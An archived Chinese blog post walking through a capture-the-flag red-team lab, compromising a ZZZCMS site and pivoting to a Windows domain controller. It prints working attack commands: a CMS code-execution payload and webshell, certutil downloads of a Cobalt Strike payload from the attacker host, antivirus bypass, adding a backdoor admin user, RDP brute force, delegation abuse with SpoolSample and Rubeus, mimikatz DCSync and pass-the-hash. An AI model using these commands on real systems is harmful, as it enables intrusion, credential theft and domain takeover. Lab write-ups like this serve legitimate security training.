---
title: cyber-lab8
author: luo-kaihong
blog_name: zhizuijimi
blog_url: https://luo-kaihong.github.io/
source_url: https://luo-kaihong.github.io/p/cyber-lab8
published_at: '2026-01-15'
archived_at: '2027-01-01'
category: 02-redteam-intranet
tags:
- emo
summary: lab8 精简思路\n1 这个靶场非常质量，先拿zzzcms的shell，由于有杀毒软件，绕过后用powershellpayload上线cs，绕后添加用户登入后，然后爆破33主机登入，tcp beacon正向连接转发上线，然后非约束委派+打印机漏洞偷66主机域控hash，然后hash传递拿flag3
  Zzzcms 1....
license: 版权归原作者所有
content_hash: sha256:68e4c04e16241d12023c5aae7890c53fbfae2e22b51a97230967e5c9fcf1f383
---

> **原文标题**：cyber-lab8
> **作者 / 博客**：luo-kaihong（[zhizuijimi](https://luo-kaihong.github.io/)）
> **原文链接**：<https://luo-kaihong.github.io/p/cyber-lab8>
> **发布日期**：2026-01-15 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

---

# lab8

精简思路

```gdscript3
这个靶场非常质量，先拿zzzcms的shell，由于有杀毒软件，绕过后用powershellpayload上线cs，绕后添加用户登入后，然后爆破33主机登入，tcp beacon正向连接转发上线，然后非约束委派+打印机漏洞偷66主机域控hash，然后hash传递拿flag3
```

## Zzzcms 1.61 后台远程命令执行漏洞-flag1

先fscan扫描全端口

![image-20260115142224285](./images/01.webp)

80端口就是一个zzzcms,/admin到后台登入页面，然后admin/admin123456进入后台，然后打Zzzcms 1.61 后台远程命令执行漏洞

[再谈 zzzcms 代码执行，你也能审计出来的高危漏洞-腾讯云开发者社区-腾讯云](https://cloud.tencent.com/developer/article/1576196)

```
{if:assert($_request[phpinfo()])}phpinfo();{end if}
```

![image-20260115142802145](./images/02.webp)

![image-20260115142939630](./images/03.webp)

然后打一句话木马,蚁剑连接

```
{if:assert($_POST[x])}phpinfo();{end if}
```

这里必须要选base64才能连上

![image-20260115144514763](./images/04.webp)

然后根目录拿到flag1

[Cyberstrikelab-Lab8 · HYH’s Blog](https://www.hyhforever.top/posts/2025/07/cyberstrikelab-lab8/#zzzmcs)

## PowerShell Payload绕过杀毒上线cs

之后就添加用户吧，但是不是system权限，所以要先提权才能添加用户，那就要上线cs了，那之后就在kali打（本地打，cs打不了，客户端放本地，服务端只能放kali两个连不上）

```
sudo openvpn --config cyberstrikelab-lab8.ovpn --keepalive 10 60 --route-nopull --route 172.50.12.33 255.255.255.255 &
```

在蚁剑执行`tasklist /SVC`,然后识别进程，发现又杀毒软件

![image-20260115154118726](./images/05.webp)

直接生成的cs木马会被直接杀掉，这里用这个插件https://github.com/hack2fun/BypassAV，然后直接上传会超时，这里起一个http服务，然后用certutil.exe远程下载

```
certutil.exe -urlcache -split -f http://172.16.233.2/artifact_x64.exe artifact_x64.exe
```

![image-20260115155935231](./images/06.webp)

但是我咋运行都死活上不了线，不过！那就不上线exe了，生成 PowerShell Payload

![image-20260115162347833](./images/07.webp)

然后蚁剑打就上线了

![image-20260115162436967](./images/08.webp)

然后利用cs的自带插件提权，具体看

[CobaltStrike4.8汉化版带插件-CSDN博客](https://blog.csdn.net/m0_60571842/article/details/132920672)

用插件juicypotato模块提升至system权限（甜土豆失败了）

![image-20260115163715092](./images/09.webp)

然后就添加用户，远程登入呗

```
shell REG ADD HKLM\SYSTEM\CurrentControlSet\Control\Terminal" "Server /v fDenyTSConnections /t REG_DWORD /d 00000000 /f
shell net user hack Admin@123 /add
shell net localgroup Administrators hack /add
shell netsh firewall set opmode disable
```

```
xfreerdp /u:hack /p:'Admin@123' /v:172.50.12.33 /cert:ignore /tls-seclevel:0 /drive:share,/mnt/xpw/kali_shard
```

登入发现了360，把他关了，方便之后的fscan扫描

![image-20260115164529780](./images/10.webp)

上传stowaway不能直接上传exe，那就先通过压缩包上传`zip win_agent.zip win_agent.exe`然后上传，当然可以直接上传

```
certutil.exe -urlcache -split -f http://172.16.233.2/win_agent.exe win_agent.exe
```

然后搭建代理

```
./linux_x64_admin -l 172.16.233.2:8000 -s 123
win_agent.exe -c 172.16.233.2:8000 -s 123 --reconnect 8
```

![image-20260115165800866](./images/11.webp)

然后fscan开扫

![image-20260115170039449](./images/12.png)

没扫到啥，对33主机进行全端口扫描，发现3389开放

![image-20260115170215977](./images/13.png)

那就是爆破

```
proxychains4 hydra -l administrator -P pass.txt rdp://10.5.5.33 -Vv
```

![image-20260115170859169](./images/14.webp)

得到密码admin@123456,然后远程登入，得到flag2

```
proxychains4 xfreerdp /u:administrator /p:'admin@123456' /v:10.5.5.33 /cert:ignore /tls-seclevel:0 /drive:share,/mnt/xpw/kali_shard
```

![image-20260115185726035](./images/15.webp)

## tcp beacon正向连接上线-svc提权

然后转发上线cs,先转发代理，然后生成exe，放到33主机桌面上了

![image-20260115193305944](./images/16.webp)

与目标主机建立IPC$连接：

```
shell net use \\10.5.5.33\C$ "admin@123456" /user:Administrator
```

![image-20260115193954045](./images/17.webp)

然后测试一下是否连接

```
shell dir "\\10.5.5.33\C$\Users\Administrator\Desktop\"
```

![image-20260115194018882](./images/18.webp)

远程创建目标主机计划任务执行木马：

```
shell schtasks /create /s 10.5.5.33 /u Administrator /p "admin@123456" /sc MINUTE /mo 1 /tn test /tr "C:\Users\Administrator\Desktop\lab8_z.exe"
```

失败，这逆向连接失败，那我正向连接，tcp正向连接是利用已上线跳板机主动与上传了木马的目标主机建立tcp连接，从而上线目标主机。设置一个tcp正向连接的监听器：

![image-20260115195648654](./images/19.webp)

使用tcp正向连接的监听器生成stageless木马，然后还是是上面一样，还是利用跳板机与目标主机建立IPC$连接

```
shell net use \\10.5.5.33\C$ "admin@123456" /user:Administrator
```

上传后管理员程序运行，然后再跳板机运行这

```
connect 10.5.5.33 4444
```

![image-20260115200547576](./images/20.webp)

[内网渗透之不出网上线CobaltStrike技巧 - smileleooo - 博客园](https://www.cnblogs.com/smileleooo/p/18275805)

输入`elevate`,发现可提权的模块， `svc-exe`

![image-20260115202228048](./images/21.webp)

然后建一个用 **SMB** 监听器。

![image-20260115203814393](./images/22.webp)

然后打

```
elevate svc-exe smb
```

![image-20260115203754622](./images/23.webp)

## 非约束委派 + 打印机漏洞

查询当前域内的非约束委派用户

```
shell C:\\Users\\Administrator\\Desktop\\AdFind.exe -b "DC=cyberstrikelab,DC=com" -f "(&(samAccountType=805306369)(userAccountControl:1.2.840.113556.1.4.803:=524288))" dn
```

![image-20260115213126021](./images/24.webp)

也就是cyberweb用户是非约束委派，上传Rubeus监听来自域控的票据

```
# 使用Rubeus监听来自域控的票据
shell C:\\Users\\Administrator\\Desktop\\Rubeus.exe monitor /interval:2 /filteruser:DC$
```

![image-20260115212541788](./images/25.webp)

利用打印机漏洞（SpoolSample）或类似攻击让域控主动连接非约束委派机器，从而生成并发送Kerberos票据给攻击者控制机器。

```
shell SpoolSample.exe DC CYBERWEB
```

用rubeus导入票据

```
shell C:\\Users\\Administrator\\Desktop\\Rubeus.exe ptt /ticket:<ticket>
```

mimikatz导出哈希,然后打哈希传递

```
shell C:\\Users\\Administrator\\Desktop\\mimikatz.exe  "lsadump::dcsync /domain:cyberstrikelab.com /user:cyberstrikelab\Administrator" "exit"
```

```
proxychains4 crackmapexec smb 10.5.5.66 -u administrator -H 9d880175be3fc0e75ebb9686f482cfa5  -d cyberstrikelab.com -x "type C:\\flag.txt"
```

![image-20260115211631675](./images/26.webp)

[奇安信攻防社区-红队域渗透技术：委派攻击汇总（全）](https://forum.butian.net/share/1591)
